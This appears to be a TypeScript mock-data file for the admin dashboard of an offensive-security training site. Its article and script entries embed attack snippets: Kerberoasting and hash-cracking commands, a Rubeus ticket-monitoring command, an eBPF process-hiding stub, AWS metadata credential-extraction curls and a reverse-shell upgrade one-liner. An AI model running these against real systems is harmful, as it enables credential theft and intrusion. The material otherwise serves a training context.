// Comprehensive Admin CMS Mock Data for CyberForge

export const adminStats = {
  totalVaultResources: 184,
  publishedResources: 152,
  draftResources: 24,
  inReviewResources: 8,
  totalTools: 42,
  totalScripts: 96,
  totalDownloads: 48920,
  activeUsers: 52400,
  premiumUsers: 8750,
  monthlyRevenue: "$42,850",
  revenueGrowth: "+18.4%",
  conversionRate: "16.7%",
  systemStatus: "Operational (99.98% Uptime)",
};

export const adminActivityLog = [
  {
    id: "act-1",
    user: "Shubham (Admin)",
    action: "Published Version 1.2 of AD Kerberoasting & Delegation Writeup",
    target: "Vault / Active Directory",
    time: "10 mins ago",
    type: "publish",
  },
  {
    id: "act-2",
    user: "System Auto-Scheduler",
    action: "Scheduled publish for 'eBPF Kernel Rootkit Analysis' for tomorrow 09:00 UTC",
    target: "Vault / Kernel Exploitation",
    time: "42 mins ago",
    type: "schedule",
  },
  {
    id: "act-3",
    user: "Alex R. (Security Editor)",
    action: "Created draft for 'Rust-based Process Injection Tool'",
    target: "Tools / Post Exploitation",
    time: "2 hours ago",
    type: "draft",
  },
  {
    id: "act-4",
    user: "Stripe Webhook",
    action: "New Pro Subscription activated ($19/mo)",
    target: "User #8842 (user_491@cyberforge.org)",
    time: "3 hours ago",
    type: "revenue",
  },
  {
    id: "act-5",
    user: "Shubham (Admin)",
    action: "Updated Site Announcement Banner: 'NEW: Cloud Pentesting Module Released'",
    target: "Notifications Center",
    time: "5 hours ago",
    type: "system",
  },
];

export const adminVaultResources = [
  {
    id: "v-101",
    title: "Active Directory Kerberoasting & Delegation Attacks",
    slug: "ad-kerberoasting-delegation-attacks",
    category: "Active Directory",
    subcategory: "Kerberos Exploitation",
    difficulty: "Advanced",
    access: "Premium",
    status: "Published",
    version: "v1.2",
    author: "Shubham (Chief Red Teamer)",
    updatedAt: "2026-07-25",
    views: 14200,
    downloads: 3840,
    shortDesc: "Complete guide on requesting TGS tickets, cracking service accounts offline, and exploiting unconstrained & constrained delegation paths.",
    tags: ["ad", "kerberos", "impacket", "delegation", "bloodhound"],
    readingTime: "18 min read",
    seoTitle: "AD Kerberoasting & Delegation Guide - CyberForge",
    featured: true,
    scheduledPublishDate: null,
    content: `# Active Directory Kerberoasting & Delegation Attacks

## 1. Overview
Kerberoasting leverages valid Active Directory domain credentials to request Kerberos TGS tickets for SPNs (Service Principal Names). The ticket response is encrypted using the target service account's NTLM password hash, allowing offline cracking using Hashcat or John the Ripper.

## 2. Enumeration with Impacket
\`\`\`bash
# Request TGS tickets for all accounts with an SPN registered
GetUserSPNs.py domain.local/user:password -dc-ip 10.10.10.10 -request -outputfile hashes.kerberoast
\`\`\`

## 3. Offline Hash Cracking
\`\`\`bash
# Hashcat mode 13100 (Kerberos 5 TGS-REP etype 23)
hashcat -m 13100 -a 0 hashes.kerberoast /usr/share/wordlists/rockyou.txt --force
\`\`\`

## 4. Unconstrained Delegation Exploitation
When a server has Unconstrained Delegation enabled, any user connecting to it sends a copy of their TGT in the delegation ticket.

> ⚠️ **Red Team Tip:** Target domain controllers or privileged servers using Rubeus or SpoolSample to force a machine connection!

\`\`\`powershell
# Monitor for incoming TGTs via Rubeus
.\\Rubeus.exe monitor /interval:5 /targetuser:DC01$
\`\`\`
`,
  },
  {
    id: "v-102",
    title: "eBPF Kernel Rootkit Architecture & Detection",
    slug: "ebpf-kernel-rootkit-architecture",
    category: "Linux Kernel",
    subcategory: "Post Exploitation",
    difficulty: "Red Team",
    access: "Premium",
    status: "Draft",
    version: "v0.9",
    author: "Alex R. (Linux Lead)",
    updatedAt: "2026-07-27",
    views: 890,
    downloads: 120,
    shortDesc: "Deep dive into eBPF bytecode injection, tracepoint hooks, socket filtering, and hiding user-space processes without altering kernel modules.",
    tags: ["linux", "ebpf", "rootkit", "kernel", "persistence"],
    readingTime: "24 min read",
    seoTitle: "eBPF Kernel Rootkit Deep Dive",
    featured: false,
    scheduledPublishDate: "2026-07-29T09:00:00Z",
    content: `# eBPF Kernel Rootkit Architecture

eBPF (Extended Berkeley Packet Filter) allows running sandboxed code inside the Linux kernel without changing kernel source code or loading LKM modules.

## Key Primitives
- **kprobes / kretprobes**: Attaching to kernel function entry and return paths.
- **tracepoints**: Stable kernel instrument points.
- **socket_filter**: Direct network packet manipulation.

\`\`\`c
#include <linux/bpf.h>
#include <bpf/bpf_helpers.h>

SEC("kprobe/__x64_sys_getdents64")
int bpf_hide_process(struct pt_regs *ctx) {
    // Override getdents64 syscall to filter hidden PIDs
    return 0;
}
char LICENSE[] SEC("license") = "GPL";
\`\`\`
`,
  },
  {
    id: "v-103",
    title: "Web App Penetration Testing Checklist & Methodology",
    slug: "web-app-pentesting-checklist",
    category: "Web Security",
    subcategory: "OWASP Top 10",
    difficulty: "Beginner",
    access: "Free",
    status: "Published",
    version: "v2.1",
    author: "CyberForge Team",
    updatedAt: "2026-07-20",
    views: 32100,
    downloads: 12400,
    shortDesc: "Standard operational procedure for web application assessments covering auth bypass, GraphQL, SSRF, SQLi, and CORS misconfigurations.",
    tags: ["web", "owasp", "checklist", "burp", "ssrf", "sqli"],
    readingTime: "12 min read",
    seoTitle: "OWASP Web Pentesting Checklist 2026",
    featured: true,
    scheduledPublishDate: null,
    content: `# Web Application Penetration Testing Methodology

## Phase 1: Reconnaissance & Mapping
1. Subdomain Enumeration (\`subfinder\`, \`amass\`, \`crt.sh\`)
2. Port Scanning & Service Fingerprinting (\`nmap -sC -sV\`)
3. Directory Brute Forcing (\`gobuster\`, \`ffuf\`)
4. Tech Stack Analysis (\`wappalyzer\`)

## Phase 2: Vulnerability Analysis
- [ ] Authentication Bypasses
- [ ] Broken Access Control (IDOR)
- [ ] SSRF (Server-Side Request Forgery)
- [ ] Command Injection & SQL Injection
- [ ] CORS & WebSocket Security
`,
  },
  {
    id: "v-104",
    title: "AWS & GCP Cloud IAM Escalation Techniques",
    slug: "aws-gcp-cloud-iam-escalation",
    category: "Cloud Security",
    subcategory: "AWS / GCP",
    difficulty: "Intermediate",
    access: "Premium",
    status: "In Review",
    version: "v1.0",
    author: "Elena M. (Cloud Security)",
    updatedAt: "2026-07-26",
    views: 4120,
    downloads: 890,
    shortDesc: "Exploiting misconfigured IAM roles, EC2 metadata IMDSv2 bypasses, GCP service account token creation, and policy privilege escalation.",
    tags: ["cloud", "aws", "gcp", "iam", "prowler", "pacu"],
    readingTime: "15 min read",
    seoTitle: "AWS & GCP Cloud IAM Privilege Escalation",
    featured: false,
    scheduledPublishDate: null,
    content: `# AWS & GCP Cloud IAM Escalation

Exploiting missing permission boundaries in Cloud Infrastructure.

## AWS IMDSv2 Extraction via SSRF
\`\`\`bash
TOKEN=$(curl -X PUT "http://169.254.169.254/latest/api/token" -H "X-aws-ec2-metadata-token-ttl-seconds: 21600")
curl -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/meta-data/iam/security-credentials/
\`\`\`
`,
  }
];

export const adminTools = [
  {
    id: "tool-1",
    name: "ForgeRecon-Go",
    slug: "forgerecon-go",
    category: "Reconnaissance",
    language: "Go",
    os: ["Linux", "macOS", "Windows"],
    version: "v2.4.0",
    access: "Free",
    status: "Published",
    stars: 1240,
    downloads: 18400,
    repoUrl: "https://github.com/cyberforge/forgerecon-go",
    description: "High-speed multi-threaded subdomain discovery, HTTP status probing, and CNAME takeover detection engine written in Go.",
    installation: "go install github.com/cyberforge/forgerecon-go@latest",
    usage: "forgerecon -d target.com -o results.txt --threads 100",
    dependencies: ["libpcap-dev", "go 1.22+"],
    tags: ["go", "recon", "subdomain", "takeover"],
  },
  {
    id: "tool-2",
    name: "PyKerberX",
    slug: "pykerberx",
    category: "Active Directory",
    language: "Python",
    os: ["Linux", "Windows"],
    version: "v1.1.2",
    access: "Premium",
    status: "Published",
    stars: 890,
    downloads: 6200,
    repoUrl: "https://github.com/cyberforge/pykerberx",
    description: "Automated Kerberos AS-REP roasting, Kerberoasting, and ticket ticket cache manipulation tool with built-in Hashcat exporter.",
    installation: "pip install pykerberx",
    usage: "pykerberx --domain Corp.local --dc-ip 10.10.10.5 --roast",
    dependencies: ["impacket", "pycryptodome"],
    tags: ["python", "kerberos", "ad", "roasting"],
  },
  {
    id: "tool-3",
    name: "RustInjector",
    slug: "rustinjector",
    category: "Post Exploitation",
    language: "Rust",
    os: ["Windows"],
    version: "v1.0.0",
    access: "Exclusive",
    status: "Draft",
    stars: 430,
    downloads: 1100,
    repoUrl: "https://github.com/cyberforge/rustinjector",
    description: "Memory indirect syscall shellcode injection framework utilizing custom PE loaders and ETW/AMSI unhooking routines.",
    installation: "cargo build --release",
    usage: "RustInjector.exe -p 4432 -s shellcode.bin --method indirect",
    dependencies: ["Rust toolchain", "MSVC"],
    tags: ["rust", "injection", "evasion", "windows"],
  }
];

export const adminScripts = [
  {
    id: "script-1",
    name: "One-Liner Linux SUID Finder & GTFOBins Checker",
    category: "Privilege Escalation",
    language: "Bash",
    access: "Free",
    downloads: 14200,
    snippet: `find / -perm -4000 -type f 2>/dev/null | xargs ls -l | awk '{print $9}' | while read line; do echo "[+] SUID File: $line"; done`,
    description: "Recursively scans filesystem for SUID binaries and checks permissions.",
  },
  {
    id: "script-2",
    name: "PowerShell Active Directory Domain Enumerator",
    category: "Active Directory",
    language: "PowerShell",
    access: "Free",
    downloads: 9800,
    snippet: `[System.DirectoryServices.ActiveDirectory.Domain]::GetCurrentDomain().DomainControllers | Select-Object Name, IPAddress, OSVersion`,
    description: "Extracts Domain Controllers and OS metadata using native .NET classes without RSAT.",
  },
  {
    id: "script-3",
    name: "Python3 Reverse Shell Interactive TTY Upgrader",
    category: "One-Liners",
    language: "Python",
    access: "Free",
    downloads: 28400,
    snippet: `python3 -c 'import pty; pty.spawn("/bin/bash")'\n# Then press Ctrl+Z\nstty raw -echo; fg; reset\nexport TERM=xterm-256color`,
    description: "Standard operational steps to upgrade dumb netcat shells into fully interactive TTY sessions.",
  }
];

export const adminCategories = [
  {
    id: "cat-1",
    name: "Web Security",
    slug: "web-security",
    color: "#00F0FF",
    count: 48,
    order: 1,
    subcategories: ["Authentication & OAuth", "SQL Injection & NoSQLi", "SSRF & XXE", "Deserialization", "CORS & CSRF"],
  },
  {
    id: "cat-2",
    name: "Active Directory",
    slug: "active-directory",
    color: "#8B5CF6",
    count: 36,
    order: 2,
    subcategories: ["Kerberos Exploitation", "GPO & ACL Exploitation", "Domain Trust Attacks", "Certificate Services (AD CS)"],
  },
  {
    id: "cat-3",
    name: "Linux Security & Kernel",
    slug: "linux-security",
    color: "#10B981",
    count: 29,
    order: 3,
    subcategories: ["Privilege Escalation", "Container Breakout (Docker/K8s)", "eBPF Rootkits", "Capabilities & SUID"],
  },
  {
    id: "cat-4",
    name: "Cloud Security",
    slug: "cloud-security",
    color: "#F59E0B",
    count: 22,
    order: 4,
    subcategories: ["AWS IAM & S3", "GCP Service Accounts", "Azure Entra ID", "Kubernetes Exploitation"],
  },
  {
    id: "cat-5",
    name: "Reverse Engineering & Malware",
    slug: "reverse-engineering",
    color: "#EF4444",
    count: 18,
    order: 5,
    subcategories: ["x86_64 Assembly", "Ghidra Analysis", "Windows Internals", "Evasion & Unhooking"],
  }
];

export const adminTags = [
  { id: "tag-1", name: "active-directory", color: "#8B5CF6", count: 42 },
  { id: "tag-2", name: "kerberos", color: "#00F0FF", count: 28 },
  { id: "tag-3", name: "web-security", color: "#10B981", count: 54 },
  { id: "tag-4", name: "privilege-escalation", color: "#EF4444", count: 31 },
  { id: "tag-5", name: "python", color: "#F59E0B", count: 25 },
  { id: "tag-6", name: "impacket", color: "#3B82F6", count: 19 },
  { id: "tag-7", name: "bloodhound", color: "#EC4899", count: 16 },
  { id: "tag-8", name: "docker", color: "#06B6D4", count: 12 },
  { id: "tag-9", name: "ebpf", color: "#A855F7", count: 8 },
];

export const adminMediaFiles = [
  {
    id: "media-1",
    name: "ad_attack_path_diagram_2026.png",
    type: "image/png",
    size: "1.8 MB",
    dimensions: "1920x1080",
    url: "https://picsum.photos/seed/cyber1/1200/800",
    folder: "Vault Diagrams",
    createdAt: "2026-07-24",
  },
  {
    id: "media-2",
    name: "offensive_ad_cheatsheet_v2.pdf",
    type: "application/pdf",
    size: "4.2 MB",
    dimensions: "12 Pages",
    url: "/downloads/offensive_ad_cheatsheet.pdf",
    folder: "PDF Downloads",
    createdAt: "2026-07-21",
  },
  {
    id: "media-3",
    name: "custom_wordlist_top10k_passwords.txt",
    type: "text/plain",
    size: "240 KB",
    dimensions: "10,000 Lines",
    url: "/downloads/wordlist.txt",
    folder: "Wordlists",
    createdAt: "2026-07-18",
  },
  {
    id: "media-4",
    name: "rust_shellcode_loader_v1.zip",
    type: "application/zip",
    size: "12.4 MB",
    dimensions: "Archive",
    url: "/downloads/loader.zip",
    folder: "Tools Binaries",
    createdAt: "2026-07-26",
  },
];

export const adminUsers = [
  {
    id: "usr-1",
    name: "Marcus Vance",
    email: "marcus.v@secorg.io",
    role: "User",
    membership: "Premium",
    joinedDate: "2025-11-12",
    downloadsCount: 142,
    lastActive: "10 mins ago",
    status: "Active",
    totalSpent: "$228",
  },
  {
    id: "usr-2",
    name: "Sarah Jenkins",
    email: "s.jenkins@redteam.net",
    role: "User",
    membership: "Lifetime",
    joinedDate: "2025-04-01",
    downloadsCount: 380,
    lastActive: "1 hour ago",
    status: "Active",
    totalSpent: "$499",
  },
  {
    id: "usr-3",
    name: "David Chen",
    email: "dchen@cybercorp.com",
    role: "User",
    membership: "Free",
    joinedDate: "2026-01-15",
    downloadsCount: 12,
    lastActive: "Yesterday",
    status: "Active",
    totalSpent: "$0",
  },
  {
    id: "usr-4",
    name: "HackerOne_Bot_Suspicious",
    email: "test_bot99@tempmail.org",
    role: "User",
    membership: "Free",
    joinedDate: "2026-07-27",
    downloadsCount: 890,
    lastActive: "3 days ago",
    status: "Banned",
    totalSpent: "$0",
  },
];

export const adminAnalyticsData = {
  viewsOverTime: [
    { month: "Jan", views: 28400, downloads: 8200, revenue: 14200 },
    { month: "Feb", views: 32100, downloads: 9100, revenue: 18500 },
    { month: "Mar", views: 39500, downloads: 11400, revenue: 22100 },
    { month: "Apr", views: 42000, downloads: 12800, revenue: 26400 },
    { month: "May", views: 48900, downloads: 14100, revenue: 31000 },
    { month: "Jun", views: 54200, downloads: 16800, revenue: 37500 },
    { month: "Jul", views: 61800, downloads: 19400, revenue: 42850 },
  ],
  topCategories: [
    { name: "Web Security", percentage: 34 },
    { name: "Active Directory", percentage: 28 },
    { name: "Linux & Kernel", percentage: 18 },
    { name: "Cloud Security", percentage: 12 },
    { name: "Reverse Eng", percentage: 8 },
  ],
  conversionByTier: [
    { tier: "Free Tier Users", count: 43650 },
    { tier: "Pro Monthly ($19/mo)", count: 6200 },
    { tier: "Pro Annual ($180/yr)", count: 2100 },
    { tier: "Lifetime VIP Pass", count: 450 },
  ]
};

export const adminNotifications = [
  {
    id: "notif-1",
    title: "🔥 Cloud Security Pentesting Module Released!",
    message: "New 8-part hands-on guide covering AWS IAM, GCP tokens, and Kubernetes breakouts.",
    type: "announcement",
    status: "Active",
    targetAudience: "All Users",
    createdAt: "2026-07-28",
  },
  {
    id: "notif-2",
    title: "⚠️ Scheduled Database Maintenance",
    message: "The platform will undergo brief maintenance on Sunday from 02:00 to 03:00 UTC.",
    type: "maintenance",
    status: "Scheduled",
    targetAudience: "All Users",
    createdAt: "2026-07-27",
  }
];
